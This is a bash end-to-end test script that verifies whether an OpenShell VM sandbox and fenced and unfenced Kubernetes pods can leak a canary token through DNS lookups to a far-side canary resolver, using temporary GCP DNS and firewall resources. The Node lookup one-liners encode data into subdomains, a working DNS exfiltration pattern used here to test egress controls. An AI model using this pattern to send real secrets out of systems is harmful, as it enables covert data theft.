#!/usr/bin/env bash
# Live Two-Shape Far-Side DNS Exfiltration Proof ("The Check That Passed Twice")
#
# Runs the real-hardware 4-beat experiment across:
#   - Beat 0: Host-side positive control via real GCP Cloud DNS private forwarding zone
#   - Beat 1: Dedicated Linux VM inside NVIDIA OpenShell (Landlock hard_requirement)
#   - Beat 2: Unfenced Kubernetes pod under gateway-egress NetworkPolicy (proves silent downgrade)
#   - Beat 3: Fenced Kubernetes pod under OpenShell Shared Barn egress NetworkPolicy (zero port-53 egress)
#
# Requirements:
#   - gcloud CLI authenticated to a GCP project with a Linux OpenShell VM and a GKE cluster
#   - kubectl pointed at the target GKE cluster
#
# Usage:
#   GCP_PROJECT=octogee-test GCP_ZONE=us-central1-b VM_NAME=clawmas-openshell-dev \
#   K8S_NAMESPACE=octogee-test K8S_IMAGE=<gateway-image> \
#   ./scripts/run-live-two-shape-dns-e2e.sh

set -euo pipefail

GCP_PROJECT="${GCP_PROJECT:?Set GCP_PROJECT (e.g. octogee-test)}"
GCP_ZONE="${GCP_ZONE:-us-central1-b}"
VM_NAME="${VM_NAME:?Set VM_NAME (Linux VM with NVIDIA OpenShell installed)}"
K8S_NAMESPACE="${K8S_NAMESPACE:-octogee-test}"
K8S_IMAGE="${K8S_IMAGE:-node:24-slim}"
CANARY_ZONE="${CANARY_ZONE:-canary.octogee.internal}"
CANARY_TOKEN="${CANARY_TOKEN:-gift-list-4417}"
DNS_ZONE_RESOURCE="${DNS_ZONE_RESOURCE:-dns-canary-e2e-temp}"
FW_RULE_NAME="${FW_RULE_NAME:-allow-cloud-dns-to-canary-e2e}"
VM_TAG="${VM_TAG:-dns-canary-e2e}"

VM_IP="$(gcloud compute instances describe "${VM_NAME}" \
  --project="${GCP_PROJECT}" --zone="${GCP_ZONE}" \
  --format='get(networkInterfaces[0].networkIP)')"

echo "Using far-side DNS canary VM: ${VM_NAME} (${VM_IP}), zone: ${CANARY_ZONE}"

cleanup() {
  echo "Cleaning up temporary Kubernetes & GCP Cloud DNS resources..."
  kubectl -n "${K8S_NAMESPACE}" delete pod dns-e2e-gke-unfenced dns-e2e-gke-fenced --ignore-not-found=true >/dev/null 2>&1 || true
  kubectl -n "${K8S_NAMESPACE}" delete networkpolicy dns-e2e-openshell-fenced-egress --ignore-not-found=true >/dev/null 2>&1 || true
  gcloud dns managed-zones delete "${DNS_ZONE_RESOURCE}" --project="${GCP_PROJECT}" --quiet >/dev/null 2>&1 || true
  gcloud compute firewall-rules delete "${FW_RULE_NAME}" --project="${GCP_PROJECT}" --quiet >/dev/null 2>&1 || true
  gcloud compute instances remove-tags "${VM_NAME}" --project="${GCP_PROJECT}" --zone="${GCP_ZONE}" --tags="${VM_TAG}" >/dev/null 2>&1 || true
}
trap cleanup EXIT

gcloud compute instances add-tags "${VM_NAME}" --project="${GCP_PROJECT}" --zone="${GCP_ZONE}" --tags="${VM_TAG}"
gcloud compute firewall-rules create "${FW_RULE_NAME}" \
  --project="${GCP_PROJECT}" --network=default --direction=INGRESS --action=ALLOW \
  --rules=udp:53,tcp:53 --source-ranges=35.199.192.0/19 --target-tags="${VM_TAG}"
gcloud dns managed-zones create "${DNS_ZONE_RESOURCE}" \
  --project="${GCP_PROJECT}" --description="Temporary far-side DNS canary E2E test zone" \
  --dns-name="${CANARY_ZONE}." --visibility=private --networks=default \
  --forwarding-targets="${VM_IP}"

echo "=== Beat 1: Dedicated VM inside NVIDIA OpenShell + Host Positive Control ==="
gcloud compute ssh "${VM_NAME}" --project="${GCP_PROJECT}" --zone="${GCP_ZONE}" --command="set -e
export PATH=\"/snap/bin:\$PATH\"
curl -fsS -X POST http://127.0.0.1:4053/reset >/dev/null
openshell --workspace workshop sandbox exec dns-e2e-vm -- /usr/local/bin/node -e '
  const dns = require(\"node:dns\");
  dns.lookup(\"${CANARY_TOKEN}-vm-openshell.${CANARY_ZONE}\", { all: true, family: 4 }, (err, addrs) => {
    if (err) { console.log(\"DNS_BLOCKED:\" + err.code); return; }
    console.log(\"RESOLVED:\" + addrs.map(a => a.address).join(\",\"));
  });
'
node -e '
  const dns = require(\"node:dns\");
  dns.lookup(\"ctrl-beat1-vm.${CANARY_ZONE}\", { all: true, family: 4 }, (err) => {
    console.log(\"HOST_POSITIVE_CONTROL:\" + (err ? err.code : \"RESOLVED\"));
  });
'
sleep 1
curl -fsS http://127.0.0.1:4053/events
"

echo "=== Beat 2: Unfenced Kubernetes Pod (gateway-egress allows port 53 to cluster DNS) ==="
gcloud compute ssh "${VM_NAME}" --project="${GCP_PROJECT}" --zone="${GCP_ZONE}" --command='curl -fsS -X POST http://127.0.0.1:4053/reset >/dev/null'
kubectl -n "${K8S_NAMESPACE}" run dns-e2e-gke-unfenced --rm -i --restart=Never \
  --image="${K8S_IMAGE}" --labels="app=octogee-gateway,dns-e2e-temp=true" --command -- \
  node -e "
    const dns = require('node:dns');
    dns.lookup('${CANARY_TOKEN}-gke-unfenced.${CANARY_ZONE}', { all: true, family: 4 }, (err, addrs) => {
      if (err) { console.log('DNS_BLOCKED:' + err.code); return; }
      console.log('RESOLVED:' + addrs.map(a => a.address).join(','));
    });
  "
gcloud compute ssh "${VM_NAME}" --project="${GCP_PROJECT}" --zone="${GCP_ZONE}" --command='sleep 1 && curl -fsS http://127.0.0.1:4053/events'

echo "=== Beat 3: Fenced Kubernetes Pod (OpenShell Shared Barn NetworkPolicy — zero port-53 egress) ==="
gcloud compute ssh "${VM_NAME}" --project="${GCP_PROJECT}" --zone="${GCP_ZONE}" --command='curl -fsS -X POST http://127.0.0.1:4053/reset >/dev/null'
cat <<EOF | kubectl -n "${K8S_NAMESPACE}" apply -f -
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: dns-e2e-openshell-fenced-egress
spec:
  podSelector:
    matchLabels:
      dns-e2e-role: fenced-openshell-test
  policyTypes:
    - Egress
  egress:
    - to:
        - ipBlock:
            cidr: ${VM_IP}/32
      ports:
        - protocol: TCP
          port: 17670
EOF

kubectl -n "${K8S_NAMESPACE}" run dns-e2e-gke-fenced --rm -i --restart=Never \
  --image="${K8S_IMAGE}" --labels="dns-e2e-role=fenced-openshell-test,dns-e2e-temp=true" --command -- \
  node -e "
    const dns = require('node:dns');
    dns.lookup('${CANARY_TOKEN}-gke-fenced.${CANARY_ZONE}', { all: true, family: 4 }, (err, addrs) => {
      if (err) { console.log('DNS_BLOCKED:' + err.code); return; }
      console.log('RESOLVED:' + addrs.map(a => a.address).join(','));
    });
  "
gcloud compute ssh "${VM_NAME}" --project="${GCP_PROJECT}" --zone="${GCP_ZONE}" --command="
  node -e 'require(\"node:dns\").lookup(\"ctrl-beat3-vm.${CANARY_ZONE}\", { family: 4 }, () => {});'
  sleep 1
  curl -fsS http://127.0.0.1:4053/events
"
